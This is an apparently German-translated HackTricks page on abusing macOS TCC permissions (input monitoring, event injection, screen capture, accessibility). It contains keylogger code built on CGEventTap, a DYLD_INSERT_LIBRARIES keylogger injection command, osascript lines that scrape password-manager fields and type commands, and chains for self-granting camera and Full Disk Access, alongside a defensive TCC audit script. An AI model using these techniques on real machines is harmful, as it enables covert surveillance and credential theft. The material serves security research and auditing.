# <span class="translation-source-anchor" id="macos-input-monitoring-screen-capture--accessibility-abuse"></span>Missbrauch von Eingabeüberwachung, Bildschirmaufnahme und Bedienungshilfen unter macOS

{{#include ../../../banners/hacktricks-training.md}}

## <span class="translation-source-anchor" id="overview"></span>Überblick

Drei verwandte TCC-Dienste steuern, wie Anwendungen die Desktop-Sitzung des Benutzers beobachten und mit ihr interagieren können:

| TCC-Dienst | Berechtigung | Funktion |
|---|---|---|
| `kTCCServiceListenEvent` | **Eingabeüberwachung** | Alle Tastatur- und Mausereignisse systemweit auslesen (Tastenprotokollierung) |
| `kTCCServicePostEvent` | **Eingabeinjektion** | Synthetische Tastatur- und Mausereignisse auslösen |
| `kTCCServiceScreenCapture` | **Bildschirmaufnahme** | Den Bildschirmpuffer auslesen, Screenshots erstellen und den Bildschirm aufzeichnen |
| `kTCCServiceAccessibility` | **Bedienungshilfen** | Andere Anwendungen über die AXUIElement-API steuern und UI-Elemente auslesen |

Diese Berechtigungen bilden **die gefährlichste Kombination** unter macOS – zusammen ermöglichen sie:
- Vollständige Protokollierung aller Tastatureingaben (Passwörter, Nachrichten, Kreditkartendaten)
- Bildschirmaufzeichnung aller sichtbaren Inhalte
- Einschleusen synthetischer Eingaben (Schaltflächen anklicken, Dialoge bestätigen)
- Vollständige GUI-Steuerung, gleichbedeutend mit physischem Zugriff

---

## <span class="translation-source-anchor" id="input-monitoring-ktccservicelistenevent"></span>Eingabeüberwachung (kTCCServiceListenEvent)

### <span class="translation-source-anchor" id="how-it-works"></span>Funktionsweise

macOS verwendet die **`CGEventTap`-API** , damit Prozesse Eingabeereignisse aus dem Quartz-Ereignissystem abfangen können. Ein Prozess mit der Berechtigung ListenEvent kann einen Ereignis-Tap einrichten, der **jedes Tastatur- und Mausereignis** empfängt, bevor es die Zielanwendung erreicht oder nachdem es dort angekommen ist.<sup>[[1]](#references)</sup>

```objc
// Create an event tap that captures all key-down events
CGEventMask mask = CGEventMaskBit(kCGEventKeyDown) | CGEventMaskBit(kCGEventFlagsChanged);

CFMachPortRef tap = CGEventTapCreate(
    kCGSessionEventTap,        // Tap at the session level (all apps)
    kCGHeadInsertEventTap,     // Insert before the event reaches the app
    kCGEventTapOptionListenOnly, // Listen only (don't modify events)
    mask,
    eventCallback,             // Callback receives every matching event
    NULL
);

// The callback receives every keyDown in the entire session:
CGEventRef eventCallback(CGEventTapProxy proxy, CGEventType type,
                         CGEventRef event, void *userInfo) {
    UniChar chars[4];
    UniCharCount len;
    CGEventKeyboardGetUnicodeString(event, 4, &len, chars);
    // chars now contains what the user typed
    return event;
}
```

### <span class="translation-source-anchor" id="finding-entitled-binaries"></span>Berechtigte Binärdateien finden

```bash
# Find processes with input monitoring TCC grants
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"

# System-level grants
sudo sqlite3 /Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceListenEvent';"
```

### <span class="translation-source-anchor" id="attack-keylogging-via-code-injection"></span>Angriff: Tastenprotokollierung durch Code-Injektion

Wenn eine Binärdatei mit der Berechtigung „ListenEvent“ außerdem **die Bibliotheksvalidierung deaktiviert** oder **DYLD-Umgebungsvariablen zulässt**, kann ein Angreifer eine dylib einschleusen, die einen CGEventTap registriert:

```bash
# Check if the target allows code injection
codesign -d --entitlements - /path/to/input-monitor-app 2>&1 | \
  grep -E "allow-dyld|disable-library-validation"

# If both are present, inject a keylogger dylib:
DYLD_INSERT_LIBRARIES=/tmp/keylogger.dylib /path/to/input-monitor-app
```

Die eingeschleuste dylib übernimmt die ListenEvent-TCC-Berechtigung des Ziels und zeichnet alle Tastatureingaben auf.

### <span class="translation-source-anchor" id="attack-credential-harvesting"></span>Angriff: Zugangsdaten abgreifen

Ein ausgefeilter Keylogger kann Tastatureingaben mit der aktiven Anwendung abgleichen:

```objc
// Get the frontmost application to contextualize keystrokes
NSRunningApplication *frontApp = [[NSWorkspace sharedWorkspace] frontmostApplication];
NSString *appName = frontApp.localizedName;

// If appName is "Safari" or "Chrome" and the URL bar contains a login page,
// the next typed sequence is likely a password
```

---

## <span class="translation-source-anchor" id="input-injection-ktccservicepostevent"></span>Eingabeinjektion (kTCCServicePostEvent)

### <span class="translation-source-anchor" id="how-it-works-1"></span>Funktionsweise

Die PostEvent-Berechtigung ermöglicht das Erstellen eines Event-Taps mit **`kCGEventTapOptionDefault`** (Ereignisse können geändert und injiziert werden) statt mit ListenOnly.<sup>[[1]](#references)</sup> Dadurch wird Folgendes möglich:

```objc
// Inject a keystroke
CGEventRef keyDown = CGEventCreateKeyboardEvent(NULL, kVK_Return, true);
CGEventRef keyUp = CGEventCreateKeyboardEvent(NULL, kVK_Return, false);
CGEventPost(kCGSessionEventTap, keyDown);
CGEventPost(kCGSessionEventTap, keyUp);

// Inject a mouse click at coordinates
CGEventRef click = CGEventCreateMouseEvent(NULL, kCGEventLeftMouseDown,
                                           CGPointMake(100, 200),
                                           kCGMouseButtonLeft);
CGEventPost(kCGSessionEventTap, click);
```

### <span class="translation-source-anchor" id="attack-automated-tcc-prompt-approval"></span>Angriff: Automatische Bestätigung von TCC-Abfragen

Mit PostEvent kann ein Angreifer in TCC-Berechtigungsdialogen **einen Klick auf „Erlauben“ simulieren** :

```bash
# Using cliclick (if available) or direct CGEvent injection:
# 1. Trigger a TCC prompt for the malware
# 2. Wait for the dialog to appear
# 3. Inject a mouse click on the "Allow" button coordinates
# 4. Malware now has the requested permission
```

---

## <span class="translation-source-anchor" id="screen-capture-ktccservicescreencapture"></span>Bildschirmaufnahme (kTCCServiceScreenCapture)

### <span class="translation-source-anchor" id="how-it-works-2"></span>Funktionsweise

Die Berechtigung zur Bildschirmaufnahme ermöglicht das Auslesen des Bildschirmpuffers mit:
- **`CGWindowListCreateImage`** — Aufnahme eines beliebigen Fensters oder des gesamten Bildschirms
- **`ScreenCaptureKit`** (macOS 12.3+) — moderne API zum Streamen von Bildschirminhalten<sup>[[3]](#references)</sup>
- **`CGDisplayStream`** — hardwarebeschleunigte Bildschirmaufnahme

```objc
// Capture the entire main display
CGImageRef screenshot = CGWindowListCreateImage(
    CGRectInfinite,
    kCGWindowListOptionOnScreenOnly,
    kCGNullWindowID,
    kCGWindowImageDefault
);
// screenshot contains everything visible on screen
```

### <span class="translation-source-anchor" id="finding-screen-capture-clients"></span>Bildschirmaufnahme-Clients finden

```bash
# TCC database query
sqlite3 ~/Library/Application\ Support/com.apple.TCC/TCC.db \
  "SELECT client, auth_value FROM access WHERE service='kTCCServiceScreenCapture';"

# Using the scanner
sqlite3 /tmp/executables.db "
SELECT path FROM executables WHERE tccPermsStr LIKE '%kTCCServiceScreenCapture%';"
```

### <span class="translation-source-anchor" id="attack-credential-capture-via-ocr"></span>Angriff: Zugangsdaten per OCR abgreifen

Ein eingeschleuster Bildschirmaufnahmeprozess kann regelmäßig Einzelbilder aufnehmen und mithilfe von OCR Passwörter auslesen:

```bash
# Basic screen capture from a process with the TCC grant
screencapture -x /tmp/screen.png

# Capture a specific window (by window ID)
screencapture -x -l <windowID> /tmp/window.png
```

> [!WARNING]
> Seit **macOS Sonoma** wird bei Bildschirmaufnahmen ein **dauerhafter Hinweis** in der Menüleiste angezeigt. Bei älteren Versionen konnten Bildschirmaufnahmen völlig unbemerkt erfolgen. Eine kurze Aufnahme eines einzelnen Bildes kann Nutzern jedoch weiterhin entgehen.

### <span class="translation-source-anchor" id="attack-session-recording"></span>Angriff: Sitzung aufzeichnen

Eine kontinuierliche Bildschirmaufzeichnung ermöglicht die vollständige Wiedergabe der Sitzung des Benutzers:

```objc
// Using ScreenCaptureKit for streaming capture (macOS 12.3+)
// This captures frames continuously with minimal CPU impact
SCStreamConfiguration *config = [[SCStreamConfiguration alloc] init];
config.width = 1920;
config.height = 1080;
config.minimumFrameInterval = CMTimeMake(1, 5); // 5 FPS
// Stream captures everything: passwords, documents, private messages
```

---

## <span class="translation-source-anchor" id="accessibility-ktccserviceaccessibility"></span>Bedienungshilfen (kTCCServiceAccessibility)

### <span class="translation-source-anchor" id="how-it-works-3"></span>Funktionsweise

Der Zugriff auf Bedienungshilfen ermöglicht über die **AXUIElement API** die Steuerung anderer Anwendungen.<sup>[[2]](#references)</sup> Ein Prozess mit Zugriff auf Bedienungshilfen kann:

1. **Beliebige UI-Elemente in jeder Anwendung lesen** (Textfelder, Beschriftungen, Schaltflächen, Menüs)
2. **Schaltflächen anklicken** und mit Steuerelementen interagieren
3. **Text in beliebige Textfelder eingeben**
4. **In Menüs und Dialogen navigieren**
5. **Angezeigte Daten aus jeder laufenden Anwendung auslesen**

```objc
// Get the frontmost application
AXUIElementRef app = AXUIElementCreateApplication(pid);

// Get its windows
CFArrayRef windows;
AXUIElementCopyAttributeValue(app, kAXWindowsAttribute, (CFTypeRef *)&windows);

// Read a text field's value
AXUIElementRef textField = /* find the text field */;
CFTypeRef value;
AXUIElementCopyAttributeValue(textField, kAXValueAttribute, &value);
// value contains whatever text is displayed in the field
```

### <span class="translation-source-anchor" id="attack-self-granting-tcc-permissions"></span>Angriff: TCC-Berechtigungen selbst erteilen

Der gefährlichste Missbrauch von Bedienungshilfen besteht darin, **in den Systemeinstellungen zu navigieren und der eigenen Malware zusätzliche Berechtigungen zu erteilen**.<sup>[[4]](#references)</sup>

```bash
# Using osascript with accessibility access:
# Navigate to Privacy & Security > Full Disk Access
osascript -e '
tell application "System Settings"
    activate
    delay 1
end tell
tell application "System Events"
    tell process "System Settings"
        -- Navigate to Privacy & Security
        -- Click the lock to authenticate
        -- Toggle on Full Disk Access for the malware
    end tell
end tell'
```

### <span class="translation-source-anchor" id="attack-cross-application-data-scraping"></span>Angriff: Anwendungsübergreifendes Auslesen von Daten

```bash
# Read data from any application's UI
osascript -e 'tell application "System Events" to get value of text field 1 of window 1 of process "Safari"'

# Get all visible window titles
osascript -e 'tell application "System Events" to get name of every window of every process whose visible is true'

# Scrape password manager display (if unlocked and visible)
osascript -e 'tell application "System Events" to get value of every text field of window 1 of process "1Password"'
```

### <span class="translation-source-anchor" id="attack-automated-user-actions"></span>Angriff: Automatisierte Benutzeraktionen

```bash
# Click a specific UI element
osascript -e '
tell application "System Events"
    tell process "Finder"
        click button "Allow" of window 1
    end tell
end tell'

# Type text into focused field
osascript -e 'tell application "System Events" to keystroke "malicious command"'
osascript -e 'tell application "System Events" to key code 36' -- Press Enter
```

---

## <span class="translation-source-anchor" id="attack-chains"></span>Angriffsketten

### <span class="translation-source-anchor" id="chain-input-monitoring--screen-capture--complete-surveillance"></span>Kette: Eingabeüberwachung + Bildschirmaufnahme = vollständige Überwachung

```
1. Inject into binary with ListenEvent + ScreenCapture
2. CGEventTap captures all keystrokes
3. Periodic screen captures provide visual context
4. Correlate: keystroke timing + active window + screen content
5. Result: passwords, private messages, financial data
```

### <span class="translation-source-anchor" id="chain-accessibility--postevent--full-remote-control"></span>Kette: Bedienungshilfen + PostEvent = vollständige Fernsteuerung

```
1. Inject into binary with Accessibility + PostEvent
2. Use AXUIElement to read current screen state
3. Use CGEventPost to inject keystrokes and clicks
4. Navigate System Settings to grant more permissions
5. Open Terminal, type commands as if the user did it
6. Result: equivalent to physical keyboard/mouse access
```

### <span class="translation-source-anchor" id="chain-accessibility--self-grant-cameramic--surveillance"></span>Kette: Bedienungshilfen → Kamera-/Mikrofonzugriff selbst erteilen → Überwachung

```
1. Start with only Accessibility permission
2. Open System Settings > Privacy & Security > Camera
3. Use accessibility API to toggle camera access for malware
4. Repeat for Microphone, Screen Recording, Full Disk Access
5. Malware now has full surveillance capabilities
6. Result: one TCC permission escalates to total control
```

---

## <span class="translation-source-anchor" id="detection--enumeration"></span>Erkennung und Auflistung

```bash
#!/bin/bash
echo "=== TCC Input/Screen/Accessibility Audit ==="

for db in "$HOME/Library/Application Support/com.apple.TCC/TCC.db" "/Library/Application Support/com.apple.TCC/TCC.db"; do
  echo -e "\n[*] Database: $db"
  for svc in kTCCServiceListenEvent kTCCServicePostEvent kTCCServiceScreenCapture kTCCServiceAccessibility; do
    echo "  $svc:"
    sqlite3 "$db" "SELECT '    ' || client || ' (auth=' || auth_value || ')' FROM access WHERE service='$svc' AND auth_value=2;" 2>/dev/null
  done
done

echo -e "\n[*] Processes with injectable + input monitoring:"
sqlite3 /tmp/executables.db "
SELECT path FROM executables
WHERE tccPermsStr LIKE '%kTCCServiceListenEvent%'
  AND (noLibVal=1 OR allowDyldEnv=1);" 2>/dev/null
```

## <span class="translation-source-anchor" id="references"></span>Quellen

- [1] [Apple Developer — Ereignis-Taps](https://developer.apple.com/documentation/coregraphics/quartz_event_services)
- [2] [Apple Developer — Bedienungshilfen-API](https://developer.apple.com/documentation/applicationservices/axuielement_h)
- [3] [Apple-Entwickler — ScreenCaptureKit](https://developer.apple.com/documentation/screencapturekit)
- [4] [Objective-See — Synthetische Ereignisse und Sicherheit der Benutzeroberfläche unter macOS](https://objective-see.org/blog/blog_0x36.html)

{{#include ../../../banners/hacktricks-training.md}}
